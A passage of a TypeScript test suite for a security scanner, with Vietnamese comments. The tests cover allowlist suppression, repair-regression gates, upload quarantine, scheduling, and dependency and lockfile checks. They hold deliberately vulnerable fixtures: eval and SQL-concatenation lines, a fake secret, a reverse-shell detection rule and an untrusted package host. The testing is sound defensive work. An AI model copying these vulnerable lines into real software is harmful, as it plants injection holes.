  const finding = makeFinding("insecure-random", "low", "web/src/session.ts");
  const future = "2999-01-01T00:00:00.000Z";

  const suppressed = partitionScanFindings([finding], [{ rule: "insecure-random", path: "web/**", reason: "demo-only id", expiresAt: future }], "2026-01-01T00:00:00.000Z");
  assertEquals(suppressed.kept, []);
  assertEquals(suppressed.suppressed.length, 1);
  assertEquals(suppressed.suppressed[0].reason, "demo-only id");

  const expired = partitionScanFindings([finding], [{ rule: "insecure-random", reason: "old approval", expiresAt: "2020-01-01T00:00:00.000Z" }], "2026-01-01T00:00:00.000Z");
  assertEquals(expired.kept.length, 1);
  assertEquals(expired.suppressed.length, 0);

  const noReason = partitionScanFindings([finding], [{ rule: "insecure-random", reason: "   " }], "2026-01-01T00:00:00.000Z");
  assertEquals(noReason.kept.length, 1);

  const wrongPath = partitionScanFindings([finding], [{ rule: "insecure-random", path: "supabase/**", reason: "scoped elsewhere", expiresAt: future }], "2026-01-01T00:00:00.000Z");
  assertEquals(wrongPath.kept.length, 1);

  const byId = partitionScanFindings([finding], [{ id: finding.id, reason: "known fingerprint", expiresAt: future }], "2026-01-01T00:00:00.000Z");
  assertEquals(byId.kept.length, 0);

  const noAllowlist = partitionScanFindings([finding], null, "2026-01-01T00:00:00.000Z");
  assertEquals(noAllowlist.kept.length, 1);
});

Deno.test("allowlist: critical findings can never be suppressed", () => {
  const critical = makeFinding("reverse-shell", "critical", "tools/x.sh", "crit-1");
  const result = partitionScanFindings(
    [critical],
    [{ id: "crit-1", reason: "attempt to hide a critical finding", expiresAt: "2999-01-01T00:00:00.000Z" }],
    "2026-01-01T00:00:00.000Z",
  );
  assertEquals(result.kept.length, 1);
  assertEquals(result.suppressed.length, 0);
});

Deno.test("allowlist: parser is fail-safe on garbage and filters reasonless entries", () => {
  assertEquals(parseScanAllowlist(null), []);
  assertEquals(parseScanAllowlist(undefined), []);
  assertEquals(parseScanAllowlist("not json at all"), []);
  assertEquals(parseScanAllowlist('{"entries": []}'), []);
  assertEquals(parseScanAllowlist('{"entries": [{"rule": "x"}]}'), []);
  const parsed = parseScanAllowlist('{"entries": [{"rule": "insecure-random", "reason": "demo"}]}');
  assertEquals(parsed.length, 1);
  assertEquals(parsed[0].rule, "insecure-random");
});

Deno.test("summary counts low findings alongside other severities", () => {
  const findings = [
    makeFinding("a", "low", "x.ts"),
    makeFinding("b", "low", "y.ts"),
    makeFinding("c", "medium", "z.ts"),
  ];
  assertEquals(summarizeFindings(findings), { total: 3, critical: 0, high: 0, medium: 1, low: 2 });
});

// --- Pre-repair / Post-repair lifecycle -------------------------------------------

Deno.test("lifecycle: baseline defect is resolved by a safe repair and regressions surface as new", () => {
  const path = "supabase/functions/feature/index.ts";
  const vulnerable = j("const value = ev", "al(input);\nexport const run = () => value;");
  const repaired = 'const value = String(input ?? "");\nexport const run = () => value;';
  const regressed = repaired + "\n" + j("await pool.que", "ry(\"SELECT * FROM t WHERE id = \" + id);");

  const before = scanTextFile(path, vulnerable, "deep");
  assertEquals(byRule(before, "dynamic-eval").length, 1);

  const afterRepair = scanTextFile(path, repaired, "deep");
  const comparison = compareScanFindings(before, afterRepair);
  assertEquals(comparison.counts.resolved, 1);
  assertEquals(comparison.counts.new, 0);
  assertEquals(comparison.resolvedFindings[0].rule, "dynamic-eval");

  const afterRegression = scanTextFile(path, regressed, "deep");
  const regression = compareScanFindings(afterRepair, afterRegression);
  assertEquals(regression.newFindings.length, 1);
  assertEquals(regression.newFindings[0].rule, "sql-concat-query");
  // security gate bắt buộc: phát hiện mới mức high từ hậu sửa chữa → chặn
  const gateBlocks = regression.newFindings.some(finding => finding.severity === "critical" || finding.severity === "high");
  assertEquals(gateBlocks, true);
});

Deno.test("lifecycle: post-repair gate blocks on critical/high but not on medium-only findings", () => {
  const critical = scanTextFile("tools/x.sh", REVERSE_SHELL_SRC, "deep");
  const criticalSummary = summarizeFindings(critical);
  assertEquals(criticalSummary.critical, 1);
  assertEquals(criticalSummary.critical > 0 || criticalSummary.high > 0, true);

  const mediumOnly = scanTextFile("web/src/a.ts", j("const value = ev", "al(input);"), "deep");
  const mediumSummary = summarizeFindings(mediumOnly);
  assertEquals(mediumSummary.critical, 0);
  assertEquals(mediumSummary.high, 0);
  assertEquals(mediumSummary.medium, 1);
});

// --- Cách ly tệp tải lên (disposition) --------------------------------------------

Deno.test("upload disposition: critical rejects, high quarantines, medium-only allows", () => {
  const rejected = decideUploadDisposition(scanUploadFile("tool.exe", enc("junk")));
  assertEquals(rejected.disposition, "reject");

  const quarantined = decideUploadDisposition(scanUploadFile("photo.jpg", enc("#!/bin/bash\necho hi\n")));
  assertEquals(quarantined.disposition, "quarantine");

  const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]);
  assertEquals(decideUploadDisposition(scanUploadFile("photo.png", pngBytes)).disposition, "allow");

  const mediumOnly = decideUploadDisposition(scanUploadFile("notes.txt", enc("x".repeat(100)), { maxBytes: 10 }));
  assertEquals(mediumOnly.disposition, "allow");
  assert(mediumOnly.reason.length > 0);
});

// --- Lịch chạy SA05 (schedule.ts) --------------------------------------------------

Deno.test("schedule: local parts use Asia/Ho_Chi_Minh wall clock", () => {
  // 03:30Z = 10:30 ICT cùng ngày (Chủ nhật 2026-12-27)
  assertEquals(localScheduleParts(new Date("2026-12-27T03:30:00Z")), { date: "2026-12-27", weekday: 0, minutes: 630 });
  // 18:00Z = 01:00 ICT ngày hôm sau (Thứ hai 2026-12-28)
  assertEquals(localScheduleParts(new Date("2026-12-27T18:00:00Z")), { date: "2026-12-28", weekday: 1, minutes: 60 });
});

Deno.test("schedule: window is [start, end), wraps midnight, equal bounds mean all day", () => {
  assertEquals(isWithinWindow("08:00", "17:00", 480), true);
  assertEquals(isWithinWindow("08:00", "17:00", 1019), true);
  assertEquals(isWithinWindow("08:00", "17:00", 1020), false);
  assertEquals(isWithinWindow("08:00", "17:00", 479), false);

  assertEquals(isWithinWindow("22:00", "06:00", 1380), true);
  assertEquals(isWithinWindow("22:00", "06:00", 359), true);
  assertEquals(isWithinWindow("22:00", "06:00", 360), false);
  assertEquals(isWithinWindow("22:00", "06:00", 720), false);

  assertEquals(isWithinWindow("00:00", "00:00", 0), true);
  assertEquals(isWithinWindow("03:00", "03:00", 817), true);
});

Deno.test("schedule: day allowed follows mode semantics; unknown mode is not recognized", () => {
  const sunday = { date: "2026-12-27", weekday: 0, minutes: 600 };
  const base = { start_time: "00:00", end_time: "00:00" };

  assertEquals(isDayAllowed({ ...base, schedule_mode: "manual", selected_dates: ["2026-12-27"] }, sunday), true);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "manual", weekdays: [0] }, sunday), false);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "recurring", weekdays: [0] }, sunday), true);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "recurring", weekdays: [1] }, sunday), false);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "recurring", weekdays: [1], selected_dates: ["2026-12-27"] }, sunday), true);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "date_range", date_from: "2026-12-25", date_to: "2026-12-31" }, sunday), true);
  assertEquals(isDayAllowed({ ...base, schedule_mode: "date_range", date_from: "2026-12-28", date_to: "2026-12-31" }, sunday), false);

  assertEquals(isScheduleModeKnown("manual"), true);
  assertEquals(isScheduleModeKnown("recurring"), true);
  assertEquals(isScheduleModeKnown("date_range"), true);
  assertEquals(isScheduleModeKnown("hourly"), false);
  assertEquals(isScheduleModeKnown(""), false);
  // Mode lạ phải fail-closed ngay tại hàm thuần, không rơi xuống nhánh date_range (§30).
  assertEquals(isDayAllowed({ ...base, schedule_mode: "hourly", date_from: "2026-12-25", date_to: "2026-12-31", selected_dates: ["2026-12-27"] }, sunday), false);
});

Deno.test("schedule: tick allowed requires both allowed day and inside window", () => {
  const settings = { schedule_mode: "recurring", start_time: "08:00", end_time: "17:00", weekdays: [0] };
  assertEquals(isTickAllowed(settings, { date: "2026-12-27", weekday: 0, minutes: 600 }), true);
  assertEquals(isTickAllowed(settings, { date: "2026-12-27", weekday: 0, minutes: 1020 }), false);
  assertEquals(isTickAllowed(settings, { date: "2026-12-28", weekday: 1, minutes: 600 }), false);
});

// --- Vòng đọc sâu 2026-12-28: hồi quy cho các sửa lỗi logic quét -------------------

Deno.test("scanner: identical dangerous lines are reported per occurrence with stable distinct ids", () => {
  const dangerous = j("const copy = ev", "al(input);");
  const source = [dangerous, dangerous, dangerous].join("\n");
  const found = byRule(scanTextFile("web/src/dup.ts", source, "deep"), "dynamic-eval");
  assertEquals(found.length, 3);
  assertEquals(new Set(found.map(item => item.id)).size, 3);
  // Lần xuất hiện đầu giữ nguyên fingerprint cũ để baseline/allowlist không bị vỡ.
  const single = byRule(scanTextFile("web/src/dup.ts", dangerous, "deep"), "dynamic-eval");
  assertEquals(found[0].id, single[0].id);
  // Chèn dòng vô hại lên trên không làm đổi id (không churn baseline vô ích).
  const shifted = byRule(
    scanTextFile("web/src/dup.ts", `const alpha = 1;\nconst beta = 2;\n${source}`, "deep"),
    "dynamic-eval",
  );
  assertEquals(shifted.map(item => item.id), found.map(item => item.id));
  // Vẫn đếm đúng ở quick depth cho rule bí mật (fixture lắp ghép lúc chạy).
  const secretLine = j("const k = \"sb_sec", "ret_" + "x".repeat(24) + "\";");
  const secretFound = scanTextFile("web/src/dup.ts", [secretLine, secretLine].join("\n"), "quick");
  assertEquals(byRule(secretFound, "supabase-secret").length, 2);
});

Deno.test("allowlist: entry without a valid expiry never suppresses", () => {
  const finding = makeFinding("insecure-random", "low", "web/src/session.ts");
  const now = "2026-01-01T00:00:00.000Z";
  const noExpiry = partitionScanFindings(
    [finding],
    [{ rule: "insecure-random", reason: "permanent approval attempt" }],
    now,
  );
  assertEquals(noExpiry.kept.length, 1);
  assertEquals(noExpiry.suppressed.length, 0);

  const badExpiry = partitionScanFindings(
    [finding],
    [{ rule: "insecure-random", reason: "unparseable date", expiresAt: "not-a-date" }],
    now,
  );
  assertEquals(badExpiry.kept.length, 1);
  assertEquals(badExpiry.suppressed.length, 0);
});

Deno.test("dependency scan: overrides and resolutions specs are checked like dependencies", () => {
  const manifest = JSON.stringify({
    dependencies: { react: "^18.0.0" },
    overrides: {
      lodash: "git+https://example.invalid/lodash.git",
      parentpkg: { childpkg: "file:../vendored-child" },
    },
    resolutions: { express: "latest" },
  });
  const found = scanPackageJson("package.json", manifest);
  const nonRegistry = byRule(found, "dep-nonregistry-source");
  assertEquals(nonRegistry.length, 2);
  assertEquals(byRule(found, "dep-unpinned-version").length, 1);
});

Deno.test("ownership glob: question mark is a literal character, not a regex quantifier", () => {
  const rules = [{ scope: "M07", paths: ["web/src/a?.ts"] }];
  assertEquals(isExcludedM07Path("web/src/a?.ts", rules), true);
  assertEquals(isExcludedM07Path("web/src/a.ts", rules), false);
  assertEquals(isExcludedM07Path("web/src/ab.ts", rules), false);
});

Deno.test("dependency scan: deeply nested overrides are flattened recursively (regression §28)", () => {
  // npm cho phép overrides lồng nhiều cấp để ghim dependency gián tiếp; bản
  // trải phẳng đúng một cấp trước đây âm thầm bỏ qua spec từ cấp hai trở đi.
  const manifest = JSON.stringify({
    overrides: {
      parentpkg: { childpkg: { leafpkg: "git+https://example.invalid/leaf.git" } },
      "@scope/parent": { "@scope/child": "ssh://git@example.invalid/@scope/child.git" },
    },
  });
  const found = scanPackageJson("package.json", manifest);
  assertEquals(byRule(found, "dep-nonregistry-source").length, 2);
});

Deno.test("dependency scan: ssh:// spec is a non-registry source (regression §28)", () => {
  const found = scanPackageJson("package.json", JSON.stringify({
    dependencies: { "ssh-lib": "ssh://git@github.com/example/ssh-lib.git" },
  }));
  assertEquals(byRule(found, "dep-nonregistry-source").length, 1);
});

Deno.test("dependency scan: overrides nested beyond depth 8 are still checked (regression §29)", () => {
  // Bản đệ quy có trần độ sâu của §28 vẫn âm thầm bỏ qua spec sâu hơn trần;
  // flatten bằng stack lặp không còn trần nên lá ở cấp 12 vẫn bị phát hiện.
  let nested: Record<string, unknown> = { leafpkg: "git+https://example.invalid/leaf.git" };
  for (let level = 0; level < 12; level++) nested = { [`lvl${level}`]: nested };
  const found = scanPackageJson("package.json", JSON.stringify({ overrides: nested }));
  assertEquals(byRule(found, "dep-nonregistry-source").length, 1);
});

Deno.test("lockfile scan: registry host with explicit port stays trusted (regression §29)", () => {
  const withPort = JSON.stringify({
    packages: { "": { resolved: "https://registry.npmjs.org:443/react/-/react-18.tgz", integrity: "sha512-x" } },
  });
  assertEquals(byRule(scanLockfile("package-lock.json", withPort), "dep-lockfile-untrusted-host").length, 0);
  const evilWithPort = JSON.stringify({
    packages: { "": { resolved: "https://cdn.evil-example.com:8443/x.tgz", integrity: "sha512-x" } },
  });
  const found = scanLockfile("package-lock.json", evilWithPort);
  assertEquals(byRule(found, "dep-lockfile-untrusted-host").length, 1);
  assert(byRule(found, "dep-lockfile-untrusted-host")[0].message.includes("cdn.evil-example.com"));
});
